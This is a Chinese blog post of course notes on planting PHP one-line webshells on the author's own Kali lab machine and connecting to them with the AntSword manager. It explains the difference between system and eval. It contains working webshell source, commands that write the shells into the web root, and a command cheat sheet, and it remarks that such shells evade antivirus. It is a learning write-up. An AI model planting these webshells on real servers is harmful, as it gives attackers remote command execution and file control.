---
title: 一句话木马那一行代码，和蚁剑为什么连不上它
date: 2026-12-06 13:10:00
tags:
  - 一句话木马
  - Webshell
  - 蚁剑
  - PHP
categories:
  - 课程笔记
---

> 靶机：Kali GNU/Linux Rolling 2026.2，192.168.75.129，Apache/2.4.69 + PHP 8.4.22
> 工具：中国蚁剑 AntSword 2.1.16（配 Loader 4.0.3）

课上给的一句话木马是这么一行：

```php
<?php system($_REQUEST['cmd']); ?>
```

说实话第一眼看完有点不真实——就这么点东西，也叫"后门"？我照着敲进去，浏览器里访问 `?cmd=whoami`，页面上真的吐出来 `www-data`。那一刻我觉得这题十分钟就能收工。

然后我在蚁剑上卡了半个多小时，报错还挺没头没脑的：`Loading informations failed!`。

这篇主要记两件事：那一行代码到底凭什么能当后门，以及蚁剑为什么会对着它报错。

## 一、PHP 装了，不等于 Apache 会解释 PHP

先说我一开始差点搞错的地方。`php -v` 回车，出来 `PHP 8.4.22 (cli)`，看着是装好了。但注意括号里那个 **cli**——这是命令行版的 SAPI，只能说明终端里能跑 `php` 这个命令，跟 Apache 认不认 `.php` 文件是两码事。在 Debian 系里它们是分开的两个包。

所以真正的检查是看 Apache 有没有把 PHP 模块挂上：

```bash
ls /etc/apache2/mods-enabled/ | grep -i php
```

出来 `php8.4.conf` 和 `php8.4.load` 两行，才算数。我这台机器上刚好是有的（大概是之前装某个包时被带进来的），要是没有就得补 `libapache2-mod-php` 然后重启 Apache——不重启不会生效。

![PHP 版本、模块检查、写入木马并验证](/img/webshell-antsword/01-php-module.png)

图上这一屏其实把三件事都干了：确认 PHP 版本、确认模块加载、写入 `shell.php` 并用 `curl` 验证。

```bash
echo '<?php system($_REQUEST["cmd"]); ?>' | sudo tee /var/www/html/shell.php
sudo chmod 644 /var/www/html/shell.php
curl "http://127.0.0.1/shell.php?cmd=id"
```

最后那行回的是 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`。这个 `www-data` 是 Apache 进程跑的那个用户，低权限、没有家目录、不能 `sudo`——也就是说这个后门的权限天花板，从写下去那一刻就定了。

## 二、这一行到底在干什么

拆开看其实只有两个东西：

`$_REQUEST['cmd']` 负责**收参数**。GET、POST、COOKIE 里的它都认，所以浏览器地址栏里 `?cmd=` 能进，蚁剑用 POST 发也能进。

`system()` 负责**执行并回显**。它把参数当 shell 命令跑，输出直接打到页面上。

合起来就是：**参数名 `cmd`，参数值你随便给，给什么它就执行什么。** 地址栏里 `?cmd=id`、`?cmd=cat /etc/passwd`、`?cmd=ls -la /`，都行。多个参数用 `&` 隔开，跟平时看见的 `login?username=admin&password=123` 一个道理，只是这里传的不是账号密码，是命令。

所以"一句话"这个叫法的重点是：**后门本体只占一行，具体干什么不写死，全靠参数现给。** 灵活性全在调用方，服务端只需要一个能执行字符串的函数。

也正因为这样，它才难被杀毒软件抓到——没有特征代码，没有可疑进程，就是网站目录里一个几十字节的 php 文件。

## 三、蚁剑报错了，而且是两个不同的错

浏览器里一切正常，换到蚁剑就崩。第一次是这么个红色面板，一堆 JSON 里夹着：

```text
"statusCode":404
"statusMessage":"Not Found"
```

404 —— 文件根本不存在。原因很蠢：我在蚁剑里把 URL 改成了 `ant.php`，但**那个文件我还没建**。当时以为改个地址就行，忘了后门得先落到目标上。

（顺带记一笔：蚁剑的调试面板在菜单 `窗口` → `调试` 里，默认是关的。这种时候打开它，比盯着"失败"两个字猜有用得多。）

补上文件之后 404 没了，但报错变成了另一个：

```text
错误 Loading informations failed!
```

这次文件在、权限对、浏览器访问也正常，就蚁剑不行。我一开始怀疑是编码器选错，试了 `default`、`base64` 都没用。

后来去翻蚁剑自己的源码才想明白。它 PHP 模块的命令模板（`source/core/php/template/command.js`）长这样：

```php
$p=base64_decode(substr($_POST["xxx"],#randomPrefix#));
$s=base64_decode(substr($_POST["yyy"],#randomPrefix#));
...
$ret=@runcmd($r." 2>&1");
print ($ret!=0)?"ret={$ret}":"";
```

看清楚——**它发过去的是一整段 PHP 代码，不是一条 shell 命令。** 它指望目标端把这整段代码 `eval` 掉，然后在里面调 `base64_decode`、`runcmd` 这些。

而我们的 `system()` 只认 shell 命令。你把一段 PHP 代码塞给 `system`，等于在终端里敲了一行语法错误的乱码，回显自然对不上蚁剑的预期格式，于是 `Loading informations failed!`。

**这就是 `system` 和 `eval` 的区别：** 前者执行的是操作系统命令，后者执行的是 PHP 代码。蚁剑要的是后者。

所以最后我放了两个马，各干各的：

```php
// shell.php —— 浏览器演示用，?cmd=id 直接出结果
<?php system($_REQUEST["cmd"]); ?>

// ant.php —— 蚁剑专用，它要的正是 eval
<?php @eval($_POST["cmd"]); ?>
```

```bash
echo '<?php @eval($_POST["cmd"]); ?>' | sudo tee /var/www/html/ant.php
```

前面那个 `@` 是压错误输出的，不然 PHP 8 的警告会混进回显里，蚁剑解析又要出问题。

浏览器那张截图就是 `shell.php` 的成果：

![浏览器里执行 whoami](/img/webshell-antsword/02-webshell-browser.png)

## 四、蚁剑这边怎么填

添加数据的时候三个字段别填错：

| 字段 | 值 |
| --- | --- |
| URL 地址 | `http://192.168.75.129/ant.php` |
| 连接密码 | `cmd` |
| 编码器 | `default`（默认） |

密码这里填的是**参数名**，不是参数值。因为马子里写的是 `$_POST["cmd"]`，键名就叫 `cmd`；蚁剑发请求时把这个名字当键带上去，跟手敲 `?cmd=` 是一回事，只是它自动做了 URL 编码和回显处理。

连上之后右键进"虚拟终端"，就是一台没有图形界面的 shell：

```bash
whoami      # www-data
uname -a    # Linux kali 6.19.14+kali-amd64 ...
ls -la /var/www/html
```

![蚁剑虚拟终端](/img/webshell-antsword/03-antsword.png)

图上信息块里那三行是关键：`当前路径 /var/www/html`、`系统信息 Linux kali 6.19.14`、`当前用户 www-data`。这就是"我在自己电脑上，动到了那台机器"的凭据。

**这里有个细节值得说：** 蚁剑开了 `文件管理` 之后，你能像操作本地文件夹一样上传、下载、改名、删除目标服务器上的文件——不用再敲命令。这也是 webshell 比木马"好用"的地方，它不是给你一个终端，是给你一个后台。

## 五、顺手记个装蚁剑的坑

蚁剑 2.1.16 官方只发源码，得配 Loader 用。Loader 4.0.3 第一次启动会让你选一个"工作目录"，然后它自己从 GitHub 下源码——如果你那边 GitHub 不通，就会永远卡在 `下载中...[0%]`，等一小时也没用。

绕开的办法是**先把源码摊进工作目录**。Loader 的判断顺序是：工作目录里有 `package.json` 且 `name` 是 `antsword` → 直接加载，不去下载。把解压出来的源码整个拷进去，再选同一个目录，它就不下网了，几秒进主界面。

## 六、几点体会

**"一句话"不等于"简单"。** 代码短是因为功能被挪到了参数里，真正的复杂度在调用方——浏览器里手敲是一次性的，蚁剑要把它做成通用的，就得处理编码、回显、分块、错误，两边对不上就报错。

**`system` 和 `eval` 是两种能力，不是两种写法。** 前者借操作系统的力，后者借 PHP 解释器的力。选哪个不是风格问题，是看你后面接什么工具。课上给的 system 版演示"命令执行"最直观，但蚁剑要的是 eval 版——这一点题目里没写，只能自己试出来。

**权限是写死在进程上的。** 不管你敲 `whoami` 还是 `id`，回来的都是 `www-data`。想往上走，得另外找提权的路子，那已经是另一个故事了。

## 命令速查

```bash
# 检查 Apache 是否加载 PHP 模块
ls /etc/apache2/mods-enabled/ | grep -i php

# 缺模块时补装并重启
sudo apt install -y libapache2-mod-php && sudo systemctl restart apache2

# system 版（浏览器验证）
echo '<?php system($_REQUEST["cmd"]); ?>' | sudo tee /var/www/html/shell.php

# eval 版（蚁剑专用）
echo '<?php @eval($_POST["cmd"]); ?>' | sudo tee /var/www/html/ant.php

# 验证
curl "http://127.0.0.1/shell.php?cmd=id"
```

从浏览器里那一行 `?cmd=id`，到蚁剑界面里一个能点开的目录树，中间隔着的其实不是工具，是"你发的到底是什么"这个问题。想通这点，后面就顺了。
